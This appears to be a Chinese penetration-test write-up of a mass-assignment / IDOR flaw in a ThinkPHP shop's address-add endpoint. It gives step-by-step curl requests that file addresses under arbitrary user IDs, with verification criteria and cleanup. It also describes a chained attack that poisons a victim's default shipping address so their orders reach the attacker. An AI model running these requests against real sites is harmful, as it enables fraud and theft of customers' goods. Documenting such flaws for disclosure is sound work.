# 会员收货地址 addaddress 采信客户端 uid：写侧归属直控（mass-assignment / IDOR write-side）

## 0. 结论

普通会员 `POST /mobile/address/addaddress` 时，请求体里的 `uid` 被服务端**原样写入数据库**：

- 传 `uid=<自身uid>` → 新记录归自己，出现在本人地址列表；
- 传 `uid=999999999` → 建单成功、记录真实落库、读回 `info.uid=999999999`，但**不进本人列表**，且该 uid 在 `users` 表并不存在；
- 省略 `uid` → 建单成功，读回 `"uid":0`。

三点共同证明：记录归属完全由客户端参数决定，服务端**既未与会话身份比对，也未做 uid 存在性/合法性校验**（连缺省回填会话用户都没有）。这是写侧 IDOR / 对象绑定类缺陷（mass assignment），与同模块读侧 IDOR（`GET /mobile/address/editaddress/id/{n}` 遍历读他人 PII）互补：读侧枚举 uid，写侧投放地址。

## 1. 前置条件

- 任意可登录的**普通会员**账号（自建即可，地址簿是会员默认功能，无需任何特殊权限）。
- 登录后获得 `Cookie: token=<HS256 JWT>`（`sub` = 自身 uid），可带同一 `PHPSESSID`。
- 直连源站：`curl -sk --noproxy '*'` 或 `requests(trust_env=False)`；走平台/本机代理易 TLS 中断或响应被改写 → 假阴性。
- 串行请求，间隔 ≥1.3s。

## 2. 复现步骤

### 2.1 登录（取一次性 __token__ + 同一会话）

```bash
H='https://<target>'
curl -sk --noproxy '*' -c cj.txt "$H/signin" | grep -oE 'name="__token__" value="[^"]+"'
curl -sk --noproxy '*' -b cj.txt -c cj.txt -X POST "$H/signin" \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'mobile=<MEMBER_MOBILE>' \
  --data-urlencode 'password=<MEMBER_PASSWORD>' \
  --data-urlencode '__token__=<TOK>'
# → 200 {"code":200,"msg":"登陆成功","url":"/index/index"}
# → Set-Cookie: token=<HS256 JWT, sub=自身uid>
T='<JWT>'
```

### 2.2 基线（记录改动前状态）

```bash
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/index" -o base.html
# 200，记录条数 N、当前最大 id（从 editaddress 链接里取）
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/editaddress/id/<自身id>"
# 200，页面内：<input type="hidden" id="info" value='{"id":..,"uid":4,"name":"..","mobile":"..",..}'>
# 表单还含 <input type="hidden" name="uid" value="4">，即新增页把 uid 当普通可提交字段
```

### 2.3 核心：提交任意 uid 新增地址

```bash
curl -sk --noproxy '*' -X POST "$H/mobile/address/addaddress" \
  -H "Cookie: token=$T" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'id=&name=TESTUID-999&mobile=13900003333&province_text=TEST&city_text=TEST-C&address=TESTADDR-UID999&default=0&uid=999999999'
# → 200 {"code":true,"msg":"操作成功","url":"/mobile/address/index"}
```

要点：
- `id=` 必须留空串（同一控制器兼顾新增/编辑，带 id 会走 edit 分支）。
- `uid` 填任意值（本例 999999999，也可填读侧 IDOR 枚举到的真实 uid）。

### 2.4 定位新记录并读回归属

新记录不进本人列表，无法直接从 index 拿链接，需在自增段附近逐个试：

```bash
for i in <N+1> <N+2> <N+3> <N+4> <N+5>; do
  printf 'id=%-6s ' "$i"
  curl -sk --noproxy '*' -H "Cookie: token=$T" \
    "$H/mobile/address/editaddress/id/$i" | grep -oE "id=\"info\" value='[^']+'"
  sleep 1.3
done
# 命中形如：id="info" value='{"id":5820,"uid":999999999,"name":"TESTUID-999","mobile":"13900003333","address":"TESTADDR-UID999","default":0,"province_text":"TEST","city_text":"TEST-C"}'
# 不存在的 id → 500（ThinkPHP 异常页），用来跳过空洞
```

再确认它不在本人地址簿：

```bash
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/index" | grep -c 'editaddress'
# 条数未增加，且列表里没有该 id
```

### 2.5 变体：省略 uid（排除"服务端回填会话用户"）

```bash
curl -sk --noproxy '*' -X POST "$H/mobile/address/addaddress" -H "Cookie: token=$T" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'id=&name=TESTNOUID&mobile=13900003334&province_text=TEST&city_text=TEST-C&address=TESTADDR-NOUID&default=0'
# → 200 成功；读回该记录 → "uid":0
```

若 uid 被回填为会话 uid，说明该实例做了服务端强制绑定，本条不成立。

### 2.6 清理（必做）

```bash
for i in <新建的各id>; do
  curl -sk --noproxy '*' -X POST "$H/mobile/address/deladdress" -H "Cookie: token=$T" --data "id=$i"
  # → 200 {"code":true,"msg":"删除成功"}
  sleep 1.3
done
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/index"   # 复核条数/max id 回到基线
curl -sk --noproxy '*' -H "Cookie: token=$T" "$H/mobile/address/editaddress/id/<已删id>" -o /dev/null -w '%{http_code}\n'  # 500 = 已不存在
```

## 3. 判据（三条齐 = 成立）

1. **读回一致**：`GET /mobile/address/editaddress/id/<新id>` 的 `info.uid` 等于你提交的任意 uid，且 ≠ 会话 uid。
2. **不进本人簿**：新增后 `GET /mobile/address/index` 条数不增加、列表不含该 id ⇒ 记录归属确实挂在别人 uid 下，而非"自己的第二条记录"。
3. **缺省归零**：省略 `uid` 时读回 `"uid":0` ⇒ 服务端不是"用会话身份回填"，而是照抄/缺省置 0，与会话身份无绑定。

补充佐证：提交的 uid 可以是 `users` 表中不存在的值（本例 999999999 建单仍成功），说明服务端未做 uid 存在性校验，只是原样落库。

## 4. 影响与定级

- 任意会员可把自己的收货记录插入任意 uid 名下；表单 `default` 字段（复选框 `name=default value=1`）也被直接采信，可把目标 uid 的默认收货地址指向自己控制的地址 → **地址簿投毒**：受害者下单时商品寄往投放者地址；同时是社工/钓鱼前置。
- 需要知道受害者 uid（同模块读侧 IDOR 可枚举），且需受害者一次正常下单动作，故定 **high** 而非 critical。
- **本轮只写入自己的 uid 与不存在的 uid，未对任何真实第三方 uid 落数据**。"真实他人 uid 同样可写"属机制推断（同一代码路径无逐步 uid 校验、uid 未做存在性校验即入库），落地利用前须自行评估授权范围。

## 5. 负面对照 / 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `POST /mobile/address/editaddress/id/{n}` 各种 body 一律 200 `{"code":false,"msg":"操作失败"}`（~35B） | editaddress 写路径在本例不可达：不带 `info` 字段则该分支拒绝，带 `info`（哪怕是服务端原样回放的完整 JSON、极简 `{"id":n}`）一律 500 ThinkPHP 异常页。**故"改写既有记录 uid / 接管他人已有地址"未能达成**，本条只证新增侧 |
| 302 → /signin | 会话失效或该实例对该接口加了登录态校验（此时写侧不成立） |
| 200 成功但读回 uid = 会话 uid | 该实例做了服务端强制归属绑定（此时不成立，别硬报） |
| 500 ThinkPHP 异常页 | 字段缺失（尤其 `id=` 未留空串，或 province_text/city_text/address 缺失），或 id 记录不存在 |
| 新记录不在本人列表，误判为"没落库" | 正常现象即是核心证据；用自增段 +1/-1 试探 editaddress（500=空洞）定位真实新 id |
| 请求被限流 / 验证码 | 降到 ≥1.3s 串行，减少试探量（自增段 ±5 发足够） |
| 走代理得到 TLS EOF / 空响应 | 必须 `--noproxy '*'` / `trust_env=False` 直连 |

## 6. 关联条目

- 同站点同模块读侧 IDOR：`szcp5w-mobile-address-editaddress-idor-pii`（`GET /mobile/address/editaddress/id/{n}` 遍历读他人姓名/手机/详细住址，可枚举 uid）。
- 组合打法：读侧枚举 uid → 写侧按 uid 投放地址 + `default=1` → 等待受害者下单。

## 7. 检索词

IDOR、写侧越权、mass assignment、对象绑定、收货地址、addaddress、uid 直控、ThinkPHP、地址簿投毒、default 字段、会员系统、水平越权